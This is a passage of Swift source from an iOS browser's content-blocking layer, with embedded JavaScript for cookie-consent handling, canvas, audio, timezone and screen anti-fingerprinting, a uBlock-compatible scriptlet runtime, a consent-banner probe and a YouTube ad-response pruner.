        guard let url = Bundle.main.url(forResource: "autoconsent", withExtension: "js"),
              let bundle = try? String(contentsOf: url, encoding: .utf8) else {
            print("[ContentBlockerManager] Missing bundled resource: autoconsent.js")
            return nil
        }
        return bundle
    }

    /// The bundled Consent-O-Matic build (`scripts/build_consent_o_matic.py`: the extension's rule engine, all of its
    /// CMP rules, every consent category rejected). Self-contained: no messages, no network.
    nonisolated private static func loadConsentOMaticBundle() -> String? {
        guard let url = Bundle.main.url(forResource: "consent-o-matic", withExtension: "js"),
              let bundle = try? String(contentsOf: url, encoding: .utf8) else {
            print("[ContentBlockerManager] Missing bundled resource: consent-o-matic.js")
            return nil
        }
        return bundle
    }

    /// Wraps a consent bundle (autoconsent or Consent-O-Matic) so it does nothing on the sites in `skip` (ported from Z-Browser's
    /// `consentScriptSource`). The check uses the top page's host, which frames read from `ancestorOrigins`.
    /// A skipped site covers its subdomains too (`SiteContentBlocking` stores registrable domains).
    nonisolated static func consentScriptSource(bundle: String, skip: Set<String>) -> String {
        let sites = skip.sorted()
            .map { "\"" + $0.replacingOccurrences(of: "\\", with: "").replacingOccurrences(of: "\"", with: "") + "\"" }
            .joined(separator: ",")
        return """
        (function () {
          var skip = [\(sites)];
          var host = location.hostname;
          try {
            var a = location.ancestorOrigins;
            if (a && a.length) host = new URL(a[a.length - 1]).hostname;
          } catch (e) {}
          host = host.toLowerCase().replace(/^www\\./, '');
          for (var i = 0; i < skip.length; i++) {
            if (host === skip[i] || host.slice(-(skip[i].length + 1)) === '.' + skip[i]) return;
          }
        \(bundle)
        })();
        """
    }

    /// Random per app launch: canvas noise is stable for a given origin for the whole session (repeated reads
    /// match, so the noise itself can't be detected by reading twice) but differs across origins and launches.
    private static let fingerprintSessionSeed = UInt32.random(in: 1...UInt32.max)

    /// Anti-fingerprinting protections: deterministic per-origin Canvas noise, Audio noise, plus optional
    /// screen size and UTC timezone masking.
    private static func antiFingerprintingScript(maskScreen: Bool, maskTimezone: Bool) -> String {
        return """
        (function() {
            const MASK_SCREEN = \(maskScreen ? "true" : "false");
            const MASK_TZ = \(maskTimezone ? "true" : "false");
            const SESSION_SEED = \(fingerprintSessionSeed) >>> 0;

            // Skip Canvas/Audio noise on anti-bot challenge hosts so verification widgets aren't broken.
            const __prisimSkipNoise = (function() {
                try {
                    const h = String(window.location.hostname || '').toLowerCase();
                    const list = ['challenges.cloudflare.com', 'hcaptcha.com', 'recaptcha.net', 'arkoselabs.com'];
                    return list.some(d => h === d || h.endsWith('.' + d));
                } catch (e) { return false; }
            })();

            // 1. Canvas Noise: a fixed +/-1 nudge on one channel of each pixel in the top-left 16x16 block,
            // derived from (session seed, origin, pixel position). Identical content always reads back
            // identically within an origin/session; the source canvas is never modified.
            if (!__prisimSkipNoise) try {
                const NOISE_SIZE = 16;
                const ORIGIN_SEED = (function() {
                    let h = (SESSION_SEED ^ 0x811C9DC5) >>> 0;
                    let origin = 'null';
                    try { origin = String(window.location.origin); } catch (e) {}
                    for (let i = 0; i < origin.length; i++) {
                        h = Math.imul(h ^ origin.charCodeAt(i), 16777619) >>> 0;
                    }
                    return h;
                })();
                function pixelHash(x, y) {
                    let h = (ORIGIN_SEED ^ Math.imul(x + 1, 0x9E3779B1) ^ Math.imul(y + 1, 0x85EBCA77)) >>> 0;
                    h = Math.imul(h ^ (h >>> 16), 0x7FEB352D) >>> 0;
                    h = Math.imul(h ^ (h >>> 15), 0x846CA68B) >>> 0;
                    return (h ^ (h >>> 16)) >>> 0;
                }
                // Applies the noise to `data` (RGBA, `width` px wide) whose top-left pixel sits at (x0, y0) on the canvas.
                function applyNoise(data, x0, y0, width, height) {
                    const xEnd = Math.min(width, NOISE_SIZE - x0);
                    const yEnd = Math.min(height, NOISE_SIZE - y0);
                    for (let y = Math.max(0, -y0); y < yEnd; y++) {
                        for (let x = Math.max(0, -x0); x < xEnd; x++) {
                            const h = pixelHash(x0 + x, y0 + y);
                            const i = (y * width + x) * 4 + (h % 3);
                            const val = data[i];
                            const delta = (h & 8) ? 1 : -1;
                            data[i] = val === 0 ? 1 : val === 255 ? 254 : val + delta;
                        }
                    }
                }

                const origGetImageData = CanvasRenderingContext2D.prototype.getImageData;
                CanvasRenderingContext2D.prototype.getImageData = function(sx, sy, sw, sh) {
                    const img = origGetImageData.apply(this, arguments);
                    try {
                        // Normalise negative widths/heights the same way the native call does.
                        const x0 = Math.floor(sw < 0 ? sx + sw : sx);
                        const y0 = Math.floor(sh < 0 ? sy + sh : sy);
                        applyNoise(img.data, x0, y0, img.width, img.height);
                    } catch (e) {}
                    return img;
                };

                // Exports go through a noised copy so the page's own canvas is left untouched.
                function noisedCopy(canvas) {
                    if (!canvas || canvas.width <= 0 || canvas.height <= 0) return null;
                    try {
                        const copy = document.createElement('canvas');
                        copy.width = canvas.width;
                        copy.height = canvas.height;
                        const ctx = copy.getContext('2d');
                        if (!ctx) return null;
                        ctx.drawImage(canvas, 0, 0);
                        const w = Math.min(copy.width, NOISE_SIZE);
                        const h = Math.min(copy.height, NOISE_SIZE);
                        const img = origGetImageData.call(ctx, 0, 0, w, h);
                        applyNoise(img.data, 0, 0, w, h);
                        ctx.putImageData(img, 0, 0);
                        return copy;
                    } catch (e) {
                        return null;
                    }
                }

                const origToDataURL = HTMLCanvasElement.prototype.toDataURL;
                HTMLCanvasElement.prototype.toDataURL = function() {
                    const copy = noisedCopy(this);
                    return origToDataURL.apply(copy || this, arguments);
                };

                const origToBlob = HTMLCanvasElement.prototype.toBlob;
                HTMLCanvasElement.prototype.toBlob = function() {
                    const copy = noisedCopy(this);
                    return origToBlob.apply(copy || this, arguments);
                };
            } catch (e) {}

            // 2. Audio Noise (tiny imperceptible jitter on AudioBuffer & AnalyserNode)
            if (!__prisimSkipNoise) try {
                if (typeof AudioBuffer !== 'undefined') {
                    const origGetChannelData = AudioBuffer.prototype.getChannelData;
                    // Each channel's array is noised once: repeated reads return the same data instead of
                    // piling more jitter on top (which would also be a tell when read twice).
                    const noisedChannels = typeof WeakSet === 'function' ? new WeakSet() : null;
                    AudioBuffer.prototype.getChannelData = function() {
                        const arr = origGetChannelData.apply(this, arguments);
                        try {
                            if (arr && arr.length > 0 && !(noisedChannels && noisedChannels.has(arr))) {
                                if (noisedChannels) noisedChannels.add(arr);
                                const step = Math.max(1, Math.floor(arr.length / 64));
                                for (let i = 0; i < arr.length; i += step) {
                                    arr[i] += (Math.random() - 0.5) * 1e-4;
                                }
                            }
                        } catch (e) {}
                        return arr;
                    };
                    if (typeof AudioBuffer.prototype.copyFromChannel === 'function') {
                        const origCopyFromChannel = AudioBuffer.prototype.copyFromChannel;
                        AudioBuffer.prototype.copyFromChannel = function(destination) {
                            origCopyFromChannel.apply(this, arguments);
                            try {
                                if (destination && destination.length > 0) {
                                    const step = Math.max(1, Math.floor(destination.length / 64));
                                    for (let i = 0; i < destination.length; i += step) {
                                        destination[i] += (Math.random() - 0.5) * 1e-4;
                                    }
                                }
                            } catch (e) {}
                        };
                    }
                }
                if (typeof AnalyserNode !== 'undefined') {
                    const origGetFloatFreq = AnalyserNode.prototype.getFloatFrequencyData;
                    AnalyserNode.prototype.getFloatFrequencyData = function(array) {
                        origGetFloatFreq.apply(this, arguments);
                        try {
                            if (array && array.length > 0) {
                                array[0] += (Math.random() - 0.5) * 1e-4;
                            }
                        } catch (e) {}
                    };
                    if (typeof AnalyserNode.prototype.getByteFrequencyData === 'function') {
                        const origGetByteFreq = AnalyserNode.prototype.getByteFrequencyData;
                        AnalyserNode.prototype.getByteFrequencyData = function(array) {
                            origGetByteFreq.apply(this, arguments);
                            try {
                                if (array && array.length > 0) {
                                    const v = array[0];
                                    const delta = Math.random() < 0.5 ? -1 : 1;
                                    array[0] = v === 0 ? 1 : v === 255 ? 254 : v + delta;
                                }
                            } catch (e) {}
                        };
                    }
                }
            } catch (e) {}

            // 3. Optional Timezone (UTC) Masking
            // Every Date view must agree, otherwise the mismatch (e.g. offset 0 but toString() showing
            // "GMT-0500") is itself a fingerprint. Local getters/setters map to UTC, string forms print UTC,
            // and Intl/toLocale* default to the UTC zone.
            if (MASK_TZ) {
                try {
                    const DP = Date.prototype;
                    DP.getTimezoneOffset = function() { return 0; };

                    const parts = ['FullYear', 'Month', 'Date', 'Day', 'Hours', 'Minutes', 'Seconds', 'Milliseconds'];
                    for (const p of parts) {
                        const utcGet = DP['getUTC' + p];
                        if (utcGet) DP['get' + p] = function() { return utcGet.call(this); };
                        const utcSet = DP['setUTC' + p];
                        if (utcSet) DP['set' + p] = function() { return utcSet.apply(this, arguments); };
                    }
                    if (DP.getYear) DP.getYear = function() { return this.getUTCFullYear() - 1900; };

                    const DAYS = ['Sun', 'Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat'];
                    const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
                    const pad = (n, len) => String(n).padStart(len || 2, '0');
                    const year = (y) => y < 0 ? '-' + pad(-y, 6) : pad(y, 4);
                    const valid = (d) => !isNaN(Date.prototype.getTime.call(d));
                    const datePart = (d) => DAYS[d.getUTCDay()] + ' ' + MONTHS[d.getUTCMonth()] + ' '
                        + pad(d.getUTCDate()) + ' ' + year(d.getUTCFullYear());
                    const timePart = (d) => pad(d.getUTCHours()) + ':' + pad(d.getUTCMinutes()) + ':'
                        + pad(d.getUTCSeconds()) + ' GMT+0000 (Coordinated Universal Time)';
                    DP.toString = function() { return valid(this) ? datePart(this) + ' ' + timePart(this) : 'Invalid Date'; };
                    DP.toDateString = function() { return valid(this) ? datePart(this) : 'Invalid Date'; };
                    DP.toTimeString = function() { return valid(this) ? timePart(this) : 'Invalid Date'; };

                    const withUTC = (options) => {
                        const o = Object.assign({}, options);
                        if (!o.timeZone) o.timeZone = 'UTC';
                        return o;
                    };
                    for (const m of ['toLocaleString', 'toLocaleDateString', 'toLocaleTimeString']) {
                        const orig = DP[m];
                        DP[m] = function(locales, options) { return orig.call(this, locales, withUTC(options)); };
                    }

                    const OrigDTF = Intl.DateTimeFormat;
                    const DTF = function DateTimeFormat(locales, options) {
                        return new OrigDTF(locales, withUTC(options));
                    };
                    DTF.prototype = OrigDTF.prototype;
                    DTF.supportedLocalesOf = OrigDTF.supportedLocalesOf;
                    Object.defineProperty(DTF, 'toString', {
                        value: function() { return 'function DateTimeFormat() { [native code] }'; }
                    });
                    Intl.DateTimeFormat = DTF;

                    // `new Date(y, m, d, ...)` interprets its fields in local time; make it UTC to match the getters.
                    const OrigDate = Date;
                    const PDate = function Date() {
                        if (!new.target) return new OrigDate().toString();
                        const args = Array.prototype.slice.call(arguments);
                        if (args.length >= 2) {
                            return Reflect.construct(OrigDate, [OrigDate.UTC.apply(null, args)], new.target);
                        }
                        return Reflect.construct(OrigDate, args, new.target);
                    };
                    PDate.prototype = DP;
                    PDate.now = OrigDate.now;
                    PDate.parse = OrigDate.parse;
                    PDate.UTC = OrigDate.UTC;
                    Object.defineProperty(PDate, 'length', { value: 7 });
                    Object.defineProperty(PDate, 'toString', {
                        value: function() { return 'function Date() { [native code] }'; }
                    });
                    Object.defineProperty(DP, 'constructor', { value: PDate, writable: true, configurable: true, enumerable: false });
                    window.Date = PDate;
                } catch (e) {}
            }

            // 4. Optional Screen Size Masking
            // Report the smallest widely used iPhone/iPad size that contains the real screen. The value lands in
            // a large anonymity set, is identical in every frame, and stays consistent (screen >= window,
            // avail == screen, as on real iOS). Patched on Screen.prototype so no own properties appear on `screen`.
            if (MASK_SCREEN) {
                try {
                    const COMMON = [[375, 667], [375, 812], [390, 844], [393, 852], [414, 896],
                                    [428, 926], [430, 932], [768, 1024], [820, 1180]];
                    const proto = Object.getPrototypeOf(window.screen);
                    const nativeGet = (p) => {
                        const d = Object.getOwnPropertyDescriptor(proto, p);
                        return d && d.get ? () => d.get.call(window.screen) : () => 0;
                    };
                    const realW = nativeGet('width'), realH = nativeGet('height');
                    const masked = () => {
                        const rw = realW(), rh = realH();
                        const landscape = rw > rh;
                        const short = Math.min(rw, rh), long = Math.max(rw, rh);
                        const pick = COMMON.find(([w, h]) => w >= short && h >= long) || [short, long];
                        return landscape ? { w: pick[1], h: pick[0] } : { w: pick[0], h: pick[1] };
                    };
                    const define = (prop, fn) => {
                        const desc = Object.getOwnPropertyDescriptor(proto, prop);
                        if (!desc || !desc.get) return;
                        const getter = { get [prop]() { return fn(); } };
                        Object.defineProperty(proto, prop, {
                            get: Object.getOwnPropertyDescriptor(getter, prop).get,
                            enumerable: desc.enumerable,
                            configurable: true
                        });
                    };
                    define('width', () => masked().w);
                    define('height', () => masked().h);
                    define('availWidth', () => masked().w);
                    define('availHeight', () => masked().h);
                } catch (e) {}
            }
        })();
        """
    }
}

// MARK: - Scriptlets (if-domain gated)

/// A small uBlock Origin / AdGuard-compatible scriptlet runner. `scripts/build_filter_lists.py` extracts the
/// site-specific `##+js(...)` / `#%#//scriptlet(...)` rules of the bundled lists into `rules_scriptlets.json`
/// (`{"sites": {domain: [[name, args...]]}, "annoyances": {...}}`). Supported scriptlets: `json-prune`,
/// `set-constant`, `abort-on-property-read`, `abort-on-property-write`, `remove-attr`, `remove-class`.
///
/// Gating is native: before a main-frame navigation `ContentBlockerManager.setScriptlets(forHost:isPrivate:on:)` asks for the
/// host's rules, and only a site that has some gets a `.documentStart` user script in the `.page` world (the runtime
/// plus just that site's calls). Every other page gets nothing, so the engine costs nothing there.
@MainActor
final class ScriptletEngine {
    private typealias Table = [String: [[String]]]

    private var sites: Table = [:]
    private var annoyanceSites: Table = [:]
    private var loadTask: Task<Void, Never>?
    private(set) var isLoaded = false
    /// Built sources per "host|annoyances" (an empty string = no rules for that host).
    private let cache: NSCache<NSString, NSString> = {
        let cache = NSCache<NSString, NSString>()
        cache.countLimit = 128
        cache.totalCostLimit = 512 * 1024
        return cache
    }()

    func startLoading() {
        guard loadTask == nil else { return }
        loadTask = Task { @MainActor [weak self] in
            let tables = await Task.detached(priority: .userInitiated) { () -> (Table, Table) in
                Self.readTables()
            }.value
            guard let self else { return }
            self.sites = tables.0
            self.annoyanceSites = tables.1
            #if DEBUG
            // Test hook (Debug builds only): `-AGScriptletTestRules '{"localhost": [["set-constant", "a.b", "false"]]}'`.
            // Read from the raw arguments: NSArgumentDomain would parse a `{...}` value as a property list.
            let arguments = ProcessInfo.processInfo.arguments
            if let index = arguments.firstIndex(of: "-AGScriptletTestRules"), index + 1 < arguments.count,
               case let raw = arguments[index + 1],
               let data = raw.data(using: .utf8),
               let extra = try? JSONSerialization.jsonObject(with: data) as? Table {
                self.sites.merge(extra) { $0 + $1 }
            }
            #endif
            self.isLoaded = true
            self.cache.removeAllObjects()
        }
    }

    func waitUntilLoaded() async {
        startLoading()
        await loadTask?.value
    }

    func clearCache() {
        cache.removeAllObjects()
    }

    /// The user-script source for `host`, or nil when no rule targets it (or the table isn't loaded yet).
    func source(forHost rawHost: String, includeAnnoyances: Bool) -> String? {
        guard isLoaded else { return nil }
        let host = rawHost.lowercased()
        let cacheKey = host + (includeAnnoyances ? "|a" : "|")
        if let cached = cache.object(forKey: cacheKey as NSString) { return cached.length == 0 ? nil : cached as String }
        var entries: [[Any]] = []
        let labels = host.split(separator: ".")
        if !labels.isEmpty {
            // Every parent domain except the bare TLD (a single-label host such as `localhost` is itself a key).
            for start in 0..<max(1, labels.count - 1) {
                let domain = labels[start...].joined(separator: ".")
                var calls = sites[domain] ?? []
                if includeAnnoyances { calls += annoyanceSites[domain] ?? [] }
                if !calls.isEmpty { entries.append([domain, calls]) }
            }
        }
        var result = ""
        if !entries.isEmpty,
           let data = try? JSONSerialization.data(withJSONObject: entries),
           let json = String(data: data, encoding: .utf8) {
            result = "(function (entries) {\n" + Self.runtime + "\n})(" + json + ");"
        }
        // YouTube: json-prune only sees the first page's JSON; SPA navigations fetch /youtubei/v1/player and /next
        // through fetch/XHR, which this interceptor prunes too, so later videos don't get ads either.
        if YouTubeAdInterceptor.applies(toHost: host) {
            result += (result.isEmpty ? "" : "\n") + YouTubeAdInterceptor.script
        }
        // Evict individual sources under pressure instead of flushing every host at capacity.
        let cost = result.utf8.count + cacheKey.utf8.count
        if cost <= cache.totalCostLimit {
            cache.setObject(result as NSString, forKey: cacheKey as NSString, cost: cost)
        }
        return result.isEmpty ? nil : result
    }

    nonisolated private static func readTables() -> (Table, Table) {
        guard let url = Bundle.main.url(forResource: "rules_scriptlets", withExtension: "json"),
              let data = try? Data(contentsOf: url),
              let json = try? JSONSerialization.jsonObject(with: data) as? [String: Any] else { return ([:], [:]) }
        let sites = json["sites"] as? Table ?? [:]
        let annoyances = json["annoyances"] as? Table ?? [:]
        return (sites, annoyances)
    }

    /// The scriptlet runtime. `entries` is `[[domain, [[name, args...], ...]], ...]`; a frame runs the calls of the
    /// domains its own host belongs to.
    static let runtime = #"""
      'use strict';
      var host = '';
      try { host = String(location.hostname || '').toLowerCase(); } catch (e) { return; }
      if (!host) return;
      var calls = [];
      for (var i = 0; i < entries.length; i++) {
        var d = entries[i][0];
        if (host === d || host.slice(-(d.length + 1)) === '.' + d) calls = calls.concat(entries[i][1]);
      }
      if (!calls.length) return;

      var hasOwn = function (o, p) { return Object.prototype.hasOwnProperty.call(o, p); };
      var magic = 'prisim' + Math.floor(Math.random() * 982451653 + 982451653).toString(36);
      var abortError = function () { throw new ReferenceError(magic); };
      var hideAbortErrors = function () {
        if (hideAbortErrors.done) return;
        hideAbortErrors.done = true;
        window.addEventListener('error', function (e) {
          if (String(e && e.message).indexOf(magic) !== -1) { e.preventDefault(); e.stopImmediatePropagation(); }
        }, true);
      };

      // Traps `chain` ("a.b.c") below `owner`: intermediate objects that don't exist yet are trapped when assigned.
      function trapChain(owner, chain, defineLeaf) {
        var pos = chain.indexOf('.');
        if (pos === -1) { defineLeaf(owner, chain); return; }
        var prop = chain.slice(0, pos), rest = chain.slice(pos + 1);
        var value;
        try { value = owner[prop]; } catch (e) { return; }
        if (value !== null && (typeof value === 'object' || typeof value === 'function')) {
          trapChain(value, rest, defineLeaf);
          return;
        }
        var desc = Object.getOwnPropertyDescriptor(owner, prop);
        if (desc && (desc.get !== undefined || desc.configurable === false)) return;
        try {
          Object.defineProperty(owner, prop, {
            configurable: true,
            enumerable: desc ? desc.enumerable : true,
            get: function () { return value; },
            set: function (a) {
              value = a;
              if (a !== null && (typeof a === 'object' || typeof a === 'function')) trapChain(a, rest, defineLeaf);
            }
          });
        } catch (e) {}
      }

      function constant(raw) {
        switch (raw) {
          case 'undefined': return { v: undefined };
          case 'false': return { v: false };
          case 'true': return { v: true };
          case 'null': return { v: null };
          case '': case "''": case '""': case 'emptyStr': return { v: '' };
          case 'noopFunc': return { v: function () {} };
          case 'trueFunc': return { v: function () { return true; } };
          case 'falseFunc': return { v: function () { return false; } };
          case 'throwFunc': return { v: function () { throw new Error(); } };
          case 'noopCallbackFunc': return { v: function () { return function () {}; } };
          case 'noopPromiseResolve': return { v: function () { return Promise.resolve(new Response()); } };
          case 'emptyArr': case '[]': return { v: [] };
          case 'emptyObj': case '{}': return { v: {} };
          case 'yes': case 'no': case 'on': case 'off': return { v: raw };
        }
        if (/^-?\d+(\.\d+)?$/.test(raw)) return { v: Number(raw) };
        return null;
      }

      function setConstant(chain, raw) {
        var c = constant(raw === undefined ? 'undefined' : raw);
        if (!chain || !c) return;
        var owner = window;
        if (chain.indexOf('window.') === 0) chain = chain.slice(7);
        trapChain(owner, chain, function (o, prop) {
          var desc = Object.getOwnPropertyDescriptor(o, prop);
          if (desc && desc.configurable === false) return;
          try {
            Object.defineProperty(o, prop, {
              configurable: true,
              enumerable: desc ? desc.enumerable : true,
              get: function () { return c.v; },
              set: function () {}
            });
          } catch (e) {}
        });
      }

      function abortOnPropertyRead(chain) {
        if (!chain) return;
        if (chain.indexOf('window.') === 0) chain = chain.slice(7);
        hideAbortErrors();
        trapChain(window, chain, function (o, prop) {
          try { Object.defineProperty(o, prop, { configurable: true, get: abortError, set: function () {} }); } catch (e) {}
        });
      }

      function abortOnPropertyWrite(chain) {
        if (!chain) return;
        if (chain.indexOf('window.') === 0) chain = chain.slice(7);
        hideAbortErrors();
        trapChain(window, chain, function (o, prop) {
          try { delete o[prop]; } catch (e) {}
          try { Object.defineProperty(o, prop, { configurable: true, set: abortError }); } catch (e) {}
        });
      }

      // json-prune: removes paths ("a.b", "[].x", "*.y") from parsed JSON (JSON.parse and Response.json), only when
      // every required path is present.
      var pruneRules = [];
      function findOwner(root, chain, prune) {
        var owner = root;
        for (;;) {
          if (owner === null || typeof owner !== 'object') return false;
          var pos = chain.indexOf('.');
          if (pos === -1) {
            if (!prune) return chain === '*' ? Object.keys(owner).length > 0 : hasOwn(owner, chain);
            var modified = false;
            if (chain === '*') {
              for (var k in owner) { if (hasOwn(owner, k)) { delete owner[k]; modified = true; } }
            } else if (hasOwn(owner, chain)) {
              delete owner[chain];
              modified = true;
            }
            return modified;
          }
          var prop = chain.slice(0, pos), next = chain.slice(pos + 1);
          if ((prop === '[]' && Array.isArray(owner)) || prop === '*') {
            var found = false;
            for (var key in owner) {
              if (!hasOwn(owner, key)) continue;
              if (findOwner(owner[key], next, prune)) { found = true; if (!prune) return true; }
            }
            return found;
          }
          if (!hasOwn(owner, prop)) return false;
          owner = owner[prop];
          chain = next;
        }
      }
      function pruneObject(obj) {
        if (obj === null || typeof obj !== 'object') return obj;
        for (var i = 0; i < pruneRules.length; i++) {
          var r = pruneRules[i];
          try {
            var required = true;
            for (var j = 0; j < r.needles.length; j++) {
              if (!findOwner(obj, r.needles[j], false)) { required = false; break; }
            }
            if (!required) continue;
            for (var k = 0; k < r.paths.length; k++) findOwner(obj, r.paths[k], true);
          } catch (e) {}
        }
        return obj;
      }
      function jsonPrune(rawPaths, rawNeedles) {
        var paths = String(rawPaths || '').split(/ +/).filter(Boolean);
        if (!paths.length) return;
        pruneRules.push({ paths: paths, needles: String(rawNeedles || '').split(/ +/).filter(Boolean) });
        if (pruneRules.length > 1) return;
        try {
          JSON.parse = new Proxy(JSON.parse, {
            apply: function (target, thisArg, args) { return pruneObject(Reflect.apply(target, thisArg, args)); }
          });
        } catch (e) {}
        try {
          if (typeof Response !== 'undefined' && Response.prototype.json) {
            Response.prototype.json = new Proxy(Response.prototype.json, {
              apply: function (target, thisArg, args) { return Reflect.apply(target, thisArg, args).then(pruneObject); }
            });
          }
        } catch (e) {}
      }

      // remove-attr / remove-class: run when the DOM is ready (`asap`: also right away, `complete`: on load) and,
      // with `stay`, keep watching for new matches.
      function domTask(run, behavior, attributeFilter) {
        var b = String(behavior || '');
        var watch = function () {
          var queued = false;
          try {
            new MutationObserver(function () {
              if (queued) return;
              queued = true;
              setTimeout(function () { queued = false; run(); }, 30);
            }).observe(document, { childList: true, subtree: true, attributes: true, attributeFilter: attributeFilter });
          } catch (e) {}
        };
        var go = function () { run(); if (/\bstay\b/.test(b)) watch(); };
        if (/\basap\b/.test(b)) run();
        var complete = /\bcomplete\b/.test(b);
        if (document.readyState === 'complete' || (!complete && document.readyState === 'interactive')) go();
        else if (complete) window.addEventListener('load', go, { once: true });
        else document.addEventListener('DOMContentLoaded', go, { once: true });
      }
      function removeAttr(rawAttrs, selector, behavior) {
        var attrs = String(rawAttrs || '').split(/\s*\|\s*/).filter(Boolean);
        if (!attrs.length) return;
        var sel = selector || attrs.map(function (a) { return '[' + a + ']'; }).join(',');
        domTask(function () {
          try {
            document.querySelectorAll(sel).forEach(function (el) {
              attrs.forEach(function (a) { if (el.hasAttribute(a)) el.removeAttribute(a); });
            });
          } catch (e) {}
        }, behavior, attrs);
      }
      function removeClass(rawClasses, selector, behavior) {
        var classes = String(rawClasses || '').split(/\s*\|\s*/).filter(Boolean);
        if (!classes.length) return;
        var own = classes.map(function (c) { return '.' + c; }).join(',');
        var sel = selector ? selector : own;
        domTask(function () {
          try {
            document.querySelectorAll(sel).forEach(function (el) {
              classes.forEach(function (c) { if (el.classList.contains(c)) el.classList.remove(c); });
            });
          } catch (e) {}
        }, behavior, ['class']);
      }

      var table = {
        'json-prune': jsonPrune,
        'set-constant': setConstant,
        'abort-on-property-read': abortOnPropertyRead,
        'abort-on-property-write': abortOnPropertyWrite,
        'remove-attr': removeAttr,
        'remove-class': removeClass
      };
      for (var n = 0; n < calls.length; n++) {
        var fn = table[calls[n][0]];
        if (fn) { try { fn.apply(null, calls[n].slice(1)); } catch (e) {} }
      }
    """#
}

// MARK: - Lazy consent loader (stage 1 probe)

/// Stage 1 of the 2-stage cookie-banner loader. A ~1.5 KB probe in `.defaultClient` (isolated: pages can't see or
/// call it) runs at document end in the main frame and looks for consent banners / CMPs: known banner containers,
/// the TCF / CMP locator frames, CMP script hosts. It re-checks on `load` and 1.5 / 4 / 8 s later (CMPs load
/// async), and once asks native code to check the CMP globals (`__tcfapi`, `__cmp`, OneTrust, Cookiebot, Didomi,
/// `_sp_`) in the `.page` world. Only on a hit does `ContentBlockerManager.consentProbeDidFire` evaluate the full
/// autoconsent / Consent-O-Matic engine. Pages without a banner never parse those 500 KB.
enum ConsentProbe {
    static let handlerName = "prisimConsentProbe"

    @MainActor static let userScript = WKUserScript(
        source: script, injectionTime: .atDocumentEnd, forMainFrameOnly: true, in: .defaultClient
    )

    /// Evaluated in the probe's world before the engine: returns true only the first time for a document.
    static let markDone = "(function(){var P=window.__prisim=window.__prisim||{};if(P.cmpDone)return false;P.cmpDone=1;return true})()"

    /// Evaluated in the `.page` world: the name of the first CMP global found, or "".
    static let globalsCheck = """
    (function(){try{var w=window;if(typeof w.__tcfapi==='function')return '__tcfapi';if(typeof w.__cmp==='function')return '__cmp';\
    if(w.OneTrust||w.Optanon)return 'OneTrust';if(w.Cookiebot||w.CookieConsent&&w.CookieConsent.dialog)return 'Cookiebot';\
    if(w.Didomi||w.didomiOnReady)return 'Didomi';if(w._sp_||w._sp_queue)return 'sp_message';}catch(e){}return ''})()
    """

    static let script = """
    (function () {
      var P = window.__prisim = window.__prisim || {};
      if (P.cmpProbe) return;
      P.cmpProbe = 1;
      var h = window.webkit && window.webkit.messageHandlers && window.webkit.messageHandlers.\(handlerName);
      if (!h) return;
      var SEL = '#onetrust-banner-sdk,#onetrust-consent-sdk,#CybotCookiebotDialog,#didomi-host,#didomi-popup,' +
        '[id^="sp_message_container"],iframe[name="__tcfapiLocator"],iframe[name="__cmpLocator"],#qc-cmp2-container,' +
        '#truste-consent-track,.fc-consent-root,#usercentrics-root,#cmpbox,#cookiescript_injected,.cc-window,' +
        '#cookie-law-info-bar,.cky-consent-container,#iubenda-cs-banner,[id*="cookie-banner" i],[class*="cookie-banner" i],' +
        '[id*="consent-banner" i],[class*="consent-banner" i]';
      var HOSTS = /cookielaw\\.org|onetrust|cookiebot|didomi|privacy-mgmt|sourcepoint|consensu\\.org|quantcast|trustarc|usercentrics|consentmanager|iubenda/i;
      var done = false, asked = false;
      function post(reason) { if (done || P.cmpDone) return; done = true; try { h.postMessage(reason); } catch (e) {} }
      function check(askGlobals) {
        if (done || P.cmpDone) return;
        try {
          var el = document.querySelector(SEL);
          if (el) return post(el.id || el.getAttribute('name') || 'banner');
          var s = document.scripts;
          for (var i = 0; i < s.length && i < 300; i++) { if (s[i].src && HOSTS.test(s[i].src)) return post('script'); }
        } catch (e) {}
        if (askGlobals && !asked) { asked = true; try { h.postMessage('globals?'); } catch (e) {} }
      }
      function later() {
        check(false);
        setTimeout(function () { check(true); }, 1500);
        setTimeout(function () { check(false); }, 4000);
        setTimeout(function () { check(true); }, 8000);
      }
      check(false);
      if (document.readyState === 'complete') later(); else window.addEventListener('load', later, { once: true });
    })();
    """

    /// Forwards a probe hit to the manager, held weakly (content controllers retain their handlers).
    final class Handler: NSObject, WKScriptMessageHandler {
        private weak var manager: ContentBlockerManager?

        init(manager: ContentBlockerManager) {
            self.manager = manager
            super.init()
        }

        func userContentController(_ userContentController: WKUserContentController, didReceive message: WKScriptMessage) {
            MainActor.assumeIsolated {
                guard message.world == .defaultClient, message.frameInfo.isMainFrame,
                      let reason = message.body as? String, let webView = message.webView else { return }
                manager?.consentProbeDidFire(reason: String(reason.prefix(64)), frame: message.frameInfo, webView: webView)
            }
        }
    }
}

// MARK: - YouTube SPA ad interceptor

/// Paired with the `json-prune` scriptlet on YouTube: json-prune strips the ad fields from the first page's embedded
/// player JSON; this `.page`-world hook does the same for the `/youtubei/v1/player` and `/youtubei/v1/next`
/// responses that every later (SPA) video fetches through fetch / XMLHttpRequest, and drops promoted items from
/// the watch-next feed. Only those two endpoints are touched; everything else passes through unchanged.
enum YouTubeAdInterceptor {
    static func applies(toHost host: String) -> Bool {
        host == "youtube.com" || host.hasSuffix(".youtube.com")
    }

    static let script = """
    (function () {
      if (window.__prisimYTI) return;
      window.__prisimYTI = 1;
      var RE = /\\/youtubei\\/v1\\/(player|next)([?#]|$)/;
      var KEYS = ['adPlacements', 'playerAds', 'adSlots', 'adBreakHeartbeatParams'];
      var AD_ITEMS = { adSlotRenderer: 1, promotedSparklesWebRenderer: 1, promotedVideoRenderer: 1,
                       compactPromotedVideoRenderer: 1, promotedSparklesTextSearchRenderer: 1 };
      function isAd(it) { for (var k in it) { if (AD_ITEMS[k]) return true; } return false; }
      function scrub(o, depth) {
        if (!o || typeof o !== 'object' || depth > 40) return 0;
        var n = 0;
        if (Array.isArray(o)) {
          for (var i = o.length - 1; i >= 0; i--) {
            var it = o[i];
            if (it && typeof it === 'object' && !Array.isArray(it) && isAd(it)) { o.splice(i, 1); n++; }
            else n += scrub(it, depth + 1);
          }
          return n;
        }
        for (var j = 0; j < KEYS.length; j++) { if (KEYS[j] in o) { delete o[KEYS[j]]; n++; } }
